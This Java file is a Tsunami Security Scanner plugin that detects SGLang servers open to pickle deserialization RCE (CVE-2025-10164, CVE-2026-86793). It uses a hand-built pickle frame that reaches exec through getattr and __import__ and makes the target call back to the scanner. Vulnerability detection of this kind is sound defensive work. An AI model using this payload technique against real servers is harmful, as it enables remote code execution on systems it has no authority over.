/*
 * Copyright 2026 Google LLC
 *
 * Licensed under the Apache License, Version 2.0 (the "License");
 * you may not use this file except in compliance with the License.
 * You may obtain a copy of the License at
 *
 * http://www.apache.org/licenses/LICENSE-2.0
 *
 * Unless required by applicable law or agreed to in writing, software
 * distributed under the License is distributed on an "AS IS" BASIS,
 * WITHOUT WARRANTIES OR CONDITIONS OF ANY KIND, either express or implied.
 * See the License for the specific language governing permissions and
 * limitations under the License.
 */
package com.google.tsunami.plugins.detectors.rce.sglang.cve202686793;

import static com.google.common.base.Preconditions.checkNotNull;
import static com.google.common.collect.ImmutableList.toImmutableList;
import static com.google.tsunami.common.net.UrlUtils.removeTrailingSlashes;
import static com.google.tsunami.common.net.http.HttpRequest.get;
import static com.google.tsunami.common.net.http.HttpRequest.post;
import static java.nio.charset.StandardCharsets.UTF_8;

import com.google.common.annotations.VisibleForTesting;
import com.google.common.base.Ascii;
import com.google.common.collect.ImmutableList;
import com.google.common.flogger.GoogleLogger;
import com.google.gson.JsonArray;
import com.google.gson.JsonElement;
import com.google.gson.JsonObject;
import com.google.gson.JsonParseException;
import com.google.gson.JsonParser;
import com.google.protobuf.ByteString;
import com.google.protobuf.util.Timestamps;
import com.google.tsunami.common.data.NetworkServiceUtils;
import com.google.tsunami.common.net.http.HttpClient;
import com.google.tsunami.common.net.http.HttpHeaders;
import com.google.tsunami.common.net.http.HttpRequest;
import com.google.tsunami.common.net.http.HttpResponse;
import com.google.tsunami.common.net.http.HttpStatus;
import com.google.tsunami.common.time.UtcClock;
import com.google.tsunami.plugin.PluginType;
import com.google.tsunami.plugin.TcsClient;
import com.google.tsunami.plugin.VulnDetector;
import com.google.tsunami.plugin.annotations.ForWebService;
import com.google.tsunami.plugin.annotations.PluginInfo;
import com.google.tsunami.plugin.payload.PayloadSecretGenerator;
import com.google.tsunami.proto.AdditionalDetail;
import com.google.tsunami.proto.DetectionReport;
import com.google.tsunami.proto.DetectionReportList;
import com.google.tsunami.proto.DetectionStatus;
import com.google.tsunami.proto.NetworkService;
import com.google.tsunami.proto.Severity;
import com.google.tsunami.proto.TargetInfo;
import com.google.tsunami.proto.TextData;
import com.google.tsunami.proto.Vulnerability;
import com.google.tsunami.proto.VulnerabilityId;
import java.io.ByteArrayOutputStream;
import java.io.IOException;
import java.io.InterruptedIOException;
import java.net.SocketTimeoutException;
import java.nio.ByteBuffer;
import java.nio.ByteOrder;
import java.time.Clock;
import java.util.Base64;
import java.util.Objects;
import java.util.Optional;
import java.util.OptionalInt;
import java.util.regex.Matcher;
import java.util.regex.Pattern;
import javax.inject.Inject;

/**
 * A {@link VulnDetector} that detects unauthenticated SGLang HTTP servers vulnerable to unsafe
 * Python pickle deserialization in {@code POST /update_weights_from_tensor} (CVE-2025-10164 and
 * CVE-2026-86793).
 */
@ForWebService
@PluginInfo(
    type = PluginType.VULN_DETECTION,
    name = "SglangCve202686793Detector",
    version = "0.1",
    description =
        "Detects unauthenticated SGLang HTTP servers vulnerable to pickle deserialization RCE in"
            + " POST /update_weights_from_tensor (CVE-2025-10164, CVE-2026-86793).",
    author = "Tsunami Security Scanner",
    bootstrapModule = SglangCve202686793DetectorBootstrapModule.class)
public final class SglangCve202686793Detector implements VulnDetector {
  private static final GoogleLogger logger = GoogleLogger.forEnclosingClass();

  @VisibleForTesting static final String VULNERABILITY_REPORT_PUBLISHER = "GOOGLE";

  @VisibleForTesting
  static final String VULNERABILITY_REPORT_ID = "SGLANG_UPDATE_WEIGHTS_FROM_TENSOR_RCE";

  @VisibleForTesting static final String PRIMARY_CVE_ID = "CVE-2026-86793";
  @VisibleForTesting static final String LEGACY_CVE_ID = "CVE-2025-10164";

  @VisibleForTesting
  static final String VULNERABILITY_REPORT_TITLE =
      "Exposed Unauthenticated SGLang Deserialization RCE in /update_weights_from_tensor";

  @VisibleForTesting
  static final String VULN_DESCRIPTION =
      "The target exposes an unauthenticated SGLang HTTP server whose POST"
          + " /update_weights_from_tensor endpoint deserializes untrusted client-supplied tensor"
          + " metadata using Python pickle (<= 0.5.3, CVE-2025-10164) or a bypassable SafeUnpickler"
          + " allowlist allowing builtins.__import__ and builtins.getattr (0.5.4 through 0.5.20,"
          + " CVE-2026-86793). An unauthenticated remote attacker can achieve arbitrary code"
          + " execution without modifying model state.";

  @VisibleForTesting
  static final String RECOMMENDATION =
      "Upgrade SGLang to version 0.5.21 or later (which restricts SafeUnpickler to an exact"
          + " allowlist of tensor reconstruction globals), require API authentication (--api-key"
          + " and --admin-api-key), and restrict network access to SGLang HTTP ports (default"
          + " 30000) using firewall rules or private VPC/RFC 1918 networking.";

  private static final int SECRET_BYTES = 16;
  private static final int MAX_TENSOR_PARALLEL = 32;
  private static final int MAX_INFO_RESPONSE_BYTES = 256 * 1024;
  private static final int MAX_MODEL_PATH_LOG_LENGTH = 64;
  private static final Pattern SEMVER_PATTERN = Pattern.compile("^v?(\\d+)\\.(\\d+)\\.(\\d+)(.*)$");
  private static final String PICKLE_EXEC_CODE =
      """
      try:
       import urllib.request
       urllib.request.urlopen(_u,None,3.0)
      except Exception:
       pass
      """;
  private static final ImmutableList<String> MODEL_INFO_PATHS =
      ImmutableList.of("/model_info", "/get_model_info");
  private static final ImmutableList<String> SERVER_INFO_PATHS =
      ImmutableList.of("/server_info", "/get_server_info");

  private final Clock utcClock;
  private final HttpClient httpClient;
  private final TcsClient tcsClient;
  private final PayloadSecretGenerator secretGenerator;

  @Inject
  SglangCve202686793Detector(
      @UtcClock Clock utcClock,
      HttpClient httpClient,
      TcsClient tcsClient,
      PayloadSecretGenerator secretGenerator) {
    this.utcClock = checkNotNull(utcClock);
    this.httpClient = checkNotNull(httpClient).modify().setFollowRedirects(false).build();
    this.tcsClient = checkNotNull(tcsClient);
    this.secretGenerator = checkNotNull(secretGenerator);
  }

  @Override
  public ImmutableList<Vulnerability> getAdvisories() {
    return ImmutableList.of(
        Vulnerability.newBuilder()
            .setMainId(
                VulnerabilityId.newBuilder()
                    .setPublisher(VULNERABILITY_REPORT_PUBLISHER)
                    .setValue(VULNERABILITY_REPORT_ID))
            .addRelatedId(VulnerabilityId.newBuilder().setPublisher("CVE").setValue(PRIMARY_CVE_ID))
            .addRelatedId(VulnerabilityId.newBuilder().setPublisher("CVE").setValue(LEGACY_CVE_ID))
            .setSeverity(Severity.CRITICAL)
            .setTitle(VULNERABILITY_REPORT_TITLE)
            .setDescription(VULN_DESCRIPTION)
            .setRecommendation(RECOMMENDATION)
            .build());
  }

  @Override
  public DetectionReportList detect(
      TargetInfo targetInfo, ImmutableList<NetworkService> matchedServices) {
    logger.atInfo().log("SglangCve202686793Detector starts detecting.");

    if (!tcsClient.isCallbackServerEnabled()) {
      logger.atInfo().log(
          "Tsunami callback server is not enabled; skipping SglangCve202686793Detector.");
      return DetectionReportList.getDefaultInstance();
    }

    ImmutableList<NetworkService> webServices =
        matchedServices.stream()
            .filter(NetworkServiceUtils::isWebService)
            .collect(toImmutableList());

    DetectionReportList.Builder reports = DetectionReportList.newBuilder();
    for (NetworkService service : webServices) {
      if (Thread.currentThread().isInterrupted()) {
        break;
      }
      if (checkService(service) instanceof ProbeMatch match) {
        reports.addDetectionReports(buildDetectionReport(targetInfo, service, match));
      }
    }
    return reports.build();
  }

  // Intentionally avoids calling POST /begin_weight_update so in-place quantized weights and
  // serving session state are never mutated on live targets.
  private ProbeResult checkService(NetworkService service) {
    String webRoot = removeTrailingSlashes(NetworkServiceUtils.buildWebApplicationRootUrl(service));
    Optional<String> modelPath = preflightSglang(service, webRoot);
    if (modelPath.isEmpty()) {
      return NoMatch.INSTANCE;
    }

    Optional<ServerInfo> serverInfo = fetchServerInfo(service, webRoot);
    if (serverInfo.isEmpty()) {
      return NoMatch.INSTANCE;
    }
    if (serverInfo.get().version().isPresent()
        && isKnownPatchedVersion(serverInfo.get().version().get())) {
      return NoMatch.INSTANCE;
    }

    int tpSize = serverInfo.get().tpSize();
    String secret = secretGenerator.generate(SECRET_BYTES);
    String callbackUri = tcsClient.getCallbackUri(secret);
    String endpointUrl = webRoot + "/update_weights_from_tensor";

    ProbeSendStatus sendStatus = sendVerificationProbe(service, endpointUrl, callbackUri, tpSize);
    if (sendStatus != ProbeSendStatus.COMPLETED && sendStatus != ProbeSendStatus.TIMED_OUT) {
      return NoMatch.INSTANCE;
    }
    if (!tcsClient.hasOobLog(secret)) {
      return NoMatch.INSTANCE;
    }
    return new ProbeMatch(endpointUrl, modelPath.get(), tpSize);
  }

  private Optional<String> preflightSglang(NetworkService service, String webRoot) {
    for (String path : MODEL_INFO_PATHS) {
      HttpSendResult res = sendHttpRequest(get(webRoot + path).withEmptyHeaders().build(), service);
      // Immediately stop (without trying fallback paths) on CANCELLED, TIMED_OUT, or FAILED.
      if (res.response().isEmpty()) {
        return Optional.empty();
      }
      HttpResponse resp = res.response().get();
      if (resp.status() == HttpStatus.OK) {
        return readBoundedBody(resp).flatMap(SglangCve202686793Detector::parseModelPath);
      }
      if (resp.status() != HttpStatus.NOT_FOUND && resp.status() != HttpStatus.METHOD_NOT_ALLOWED) {
        return Optional.empty();
      }
    }
    return Optional.empty();
  }

  private Optional<ServerInfo> fetchServerInfo(NetworkService service, String webRoot) {
    for (String path : SERVER_INFO_PATHS) {
      HttpSendResult res = sendHttpRequest(get(webRoot + path).withEmptyHeaders().build(), service);
      // Immediately stop (without trying fallback paths) on CANCELLED, TIMED_OUT, or FAILED.
      if (res.response().isEmpty()) {
        return Optional.empty();
      }
      HttpResponse resp = res.response().get();
      if (resp.status() == HttpStatus.OK) {
        return readBoundedBody(resp).flatMap(SglangCve202686793Detector::parseServerInfo);
      }
      if (resp.status() != HttpStatus.NOT_FOUND && resp.status() != HttpStatus.METHOD_NOT_ALLOWED) {
        return Optional.empty();
      }
    }
    return Optional.empty();
  }

  @VisibleForTesting
  static Optional<String> readBoundedBody(HttpResponse response) {
    Optional<ByteString> bodyBytes = response.bodyBytes();
    if (bodyBytes.isEmpty() || bodyBytes.get().size() > MAX_INFO_RESPONSE_BYTES) {
      return Optional.empty();
    }
    return Optional.of(bodyBytes.get().toStringUtf8());
  }

  private static Optional<ServerInfo> parseServerInfo(String body) {
    Optional<JsonObject> parsed = parseJsonObject(body);
    if (parsed.isEmpty()) {
      return Optional.empty();
    }
    JsonObject obj = parsed.get();
    OptionalInt tpSize = parseTensorParallelSize(obj);
    if (tpSize.isEmpty()) {
      return Optional.empty();
    }
    return Optional.of(new ServerInfo(tpSize.getAsInt(), nonEmptyString(obj.get("version"))));
  }

  @VisibleForTesting
  static OptionalInt parseTensorParallelSize(JsonObject obj) {
    JsonElement rawTp = obj.get("tp_size");
    if (rawTp == null || !rawTp.isJsonPrimitive() || !rawTp.getAsJsonPrimitive().isNumber()) {
      return OptionalInt.empty();
    }
    int tp;
    try {
      tp = rawTp.getAsBigDecimal().intValueExact();
    } catch (NumberFormatException | ArithmeticException e) {
      return OptionalInt.empty();
    }
    if (tp < 1 || tp > MAX_TENSOR_PARALLEL) {
      return OptionalInt.empty();
    }
    return OptionalInt.of(tp);
  }

  @VisibleForTesting
  static boolean isKnownPatchedVersion(String rawVersion) {
    Matcher matcher = SEMVER_PATTERN.matcher(rawVersion.trim());
    if (!matcher.matches()) {
      return false;
    }
    int major;
    int minor;
    int patch;
    try {
      major = Integer.parseInt(matcher.group(1));
      minor = Integer.parseInt(matcher.group(2));
      patch = Integer.parseInt(matcher.group(3));
    } catch (NumberFormatException e) {
      return false;
    }
    String rest = matcher.group(4);
    if (major > 0) {
      return true;
    }
    if (minor != 5) {
      return minor > 5;
    }
    if (patch != 21) {
      return patch > 21;
    }
    return rest.isEmpty() || rest.startsWith(".post") || rest.startsWith("+");
  }

  private ProbeSendStatus sendVerificationProbe(
      NetworkService service, String endpointUrl, String callbackUri, int tpSize) {
    String encodedVerificationFrame =
        Base64.getEncoder().encodeToString(buildVerificationPickleFrame(callbackUri));
    String encodedEmptyFrame = Base64.getEncoder().encodeToString(buildEmptyListPickleFrame());
    JsonArray tensors = new JsonArray();
    tensors.add(encodedVerificationFrame);
    for (int i = 1; i < tpSize; i++) {
      tensors.add(encodedEmptyFrame);
    }
    JsonObject body = new JsonObject();
    body.add("serialized_named_tensors", tensors);
    body.addProperty("load_format", "direct");
    body.addProperty("flush_cache", false);

    HttpRequest request =
        post(endpointUrl)
            .setHeaders(
                HttpHeaders.builder()
                    .addHeader("Content-Type", "application/json")
                    .addHeader("Accept", "application/json")
                    .build())
            .setRequestBody(ByteString.copyFromUtf8(body.toString()))
            .build();
    HttpSendResult result = sendHttpRequest(request, service);
    return switch (result.status()) {
      case SUCCESS -> ProbeSendStatus.COMPLETED;
      case TIMED_OUT -> ProbeSendStatus.TIMED_OUT;
      case FAILED -> ProbeSendStatus.FAILED;
      case CANCELLED -> ProbeSendStatus.CANCELLED;
    };
  }

  private HttpSendResult sendHttpRequest(HttpRequest request, NetworkService service) {
    if (Thread.currentThread().isInterrupted()) {
      return new HttpSendResult(Optional.empty(), HttpSendStatus.CANCELLED);
    }
    try {
      return new HttpSendResult(
          Optional.of(httpClient.send(request, service)), HttpSendStatus.SUCCESS);
    } catch (SocketTimeoutException e) {
      logger.atFine().withCause(e).log(
          "HTTP timeout while sending %s to '%s'", request.method(), request.url());
      return new HttpSendResult(Optional.empty(), HttpSendStatus.TIMED_OUT);
    } catch (InterruptedIOException e) {
      if (Thread.currentThread().isInterrupted()
          || Objects.equals(e.getMessage(), "thread interrupted")
          || Objects.equals(e.getMessage(), "interrupted")) {
        Thread.currentThread().interrupt();
        logger.atFine().withCause(e).log(
            "HTTP request interrupted while sending %s to '%s'", request.method(), request.url());
        return new HttpSendResult(Optional.empty(), HttpSendStatus.CANCELLED);
      }
      logger.atFine().withCause(e).log(
          "HTTP timeout while sending %s to '%s'", request.method(), request.url());
      return new HttpSendResult(Optional.empty(), HttpSendStatus.TIMED_OUT);
    } catch (IOException e) {
      logger.atFine().withCause(e).log(
          "HTTP error while sending %s to '%s'", request.method(), request.url());
      return new HttpSendResult(Optional.empty(), HttpSendStatus.FAILED);
    }
  }

  private static Optional<String> parseModelPath(String body) {
    Optional<JsonObject> objOpt = parseJsonObject(body);
    if (objOpt.isEmpty()) {
      return Optional.empty();
    }
    JsonObject obj = objOpt.get();
    if (nonEmptyString(obj.get("tokenizer_path")).isEmpty()) {
      return Optional.empty();
    }
    return nonEmptyString(obj.get("model_path"));
  }

  private static Optional<JsonObject> parseJsonObject(String raw) {
    try {
      JsonElement element = JsonParser.parseString(raw);
      return element.isJsonObject() ? Optional.of(element.getAsJsonObject()) : Optional.empty();
    } catch (JsonParseException e) {
      return Optional.empty();
    }
  }

  private static Optional<String> nonEmptyString(JsonElement el) {
    if (el == null || !el.isJsonPrimitive() || !el.getAsJsonPrimitive().isString()) {
      return Optional.empty();
    }
    String s = el.getAsString();
    return s.isEmpty() ? Optional.empty() : Optional.of(s);
  }

  /**
   * Builds a deterministic Protocol-2 Python pickle stream resolving {@code builtins.exec} via
   * {@code builtins.getattr} and {@code builtins.__import__}, invoking {@code
   * urllib.request.urlopen(_u, None, 3.0)} inside a {@code try/except Exception: pass} block, and
   * returning an empty list so {@code update_weights_from_tensor} neither crashes the SGLang
   * process tree on outbound HTTP errors nor mutates model weights.
   */
  @VisibleForTesting
  static byte[] buildVerificationPickleFrame(String callbackUri) {
    ByteArrayOutputStream out = new ByteArrayOutputStream();
    out.write(0x80);
    out.write(0x02);
    writeAscii(out, "cbuiltins\ngetattr\n");
    out.write('(');
    writeAscii(out, "cbuiltins\n__import__\n");
    out.write('(');
    writeBinUnicode(out, "builtins");
    out.write('N');
    out.write('N');
    writeBinUnicode(out, "exec");
    out.write(0x85); // TUPLE1
    out.write('t');
    out.write('R');
    writeBinUnicode(out, "exec");
    out.write('t');
    out.write('R');
    out.write('(');
    writeBinUnicode(out, PICKLE_EXEC_CODE);
    out.write('}'); // EMPTY_DICT
    writeBinUnicode(out, "_u");
    writeBinUnicode(out, callbackUri);
    out.write('s'); // SETITEM
    out.write('t');
    out.write('R');
    out.write('0'); // POP None returned by exec(...)
    out.write(']'); // EMPTY_LIST
    out.write('.'); // STOP
    return out.toByteArray();
  }

  /** Builds a Protocol-2 pickle frame decoding to an empty list ({@code []}) for non-zero ranks. */
  @VisibleForTesting
  static byte[] buildEmptyListPickleFrame() {
    return new byte[] {(byte) 0x80, 0x02, ']', '.'};
  }

  @VisibleForTesting
  static String sanitizeModelPath(String modelPath) {
    String cleaned =
        modelPath.replaceAll("[^\\x20-\\x7E]", " ").replace("\"", "").replace("'", "").trim();
    return Ascii.truncate(cleaned, MAX_MODEL_PATH_LOG_LENGTH, "...");
  }

  private static void writeAscii(ByteArrayOutputStream out, String s) {
    byte[] raw = s.getBytes(UTF_8);
    out.write(raw, 0, raw.length);
  }

  private static void writeBinUnicode(ByteArrayOutputStream out, String s) {
    byte[] utf8 = s.getBytes(UTF_8);
    out.write('X');
    byte[] lenBytes =
        ByteBuffer.allocate(4).order(ByteOrder.LITTLE_ENDIAN).putInt(utf8.length).array();
    out.write(lenBytes, 0, lenBytes.length);
    out.write(utf8, 0, utf8.length);
  }

  private DetectionReport buildDetectionReport(
      TargetInfo targetInfo, NetworkService service, ProbeMatch match) {
    String evidence =
        String.format(
            "Verified unauthenticated SGLang deserialization RCE at %s (model_path=\"%s\","
                + " tp_size=%d) via out-of-band HTTP callback.",
            match.endpointUrl(), sanitizeModelPath(match.modelPath()), match.tpSize());
    AdditionalDetail detail =
        AdditionalDetail.newBuilder()
            .setDescription("SGLang /update_weights_from_tensor out-of-band callback verification")
            .setTextData(TextData.newBuilder().setText(evidence))
            .build();
    return DetectionReport.newBuilder()
        .setTargetInfo(targetInfo)
        .setNetworkService(service)
        .setDetectionTimestamp(Timestamps.fromMillis(utcClock.instant().toEpochMilli()))
        .setDetectionStatus(DetectionStatus.VULNERABILITY_VERIFIED)
        .setVulnerability(getAdvisories().get(0).toBuilder().addAdditionalDetails(detail).build())
        .build();
  }

  private record ServerInfo(int tpSize, Optional<String> version) {}

  private sealed interface ProbeResult permits ProbeMatch, NoMatch {}

  private record ProbeMatch(String endpointUrl, String modelPath, int tpSize)
      implements ProbeResult {}

  private enum NoMatch implements ProbeResult {
    INSTANCE
  }

  private enum ProbeSendStatus {
    COMPLETED,
    TIMED_OUT,
    FAILED,
    CANCELLED
  }

  private enum HttpSendStatus {
    SUCCESS,
    TIMED_OUT,
    FAILED,
    CANCELLED
  }

  private record HttpSendResult(Optional<HttpResponse> response, HttpSendStatus status) {}
}
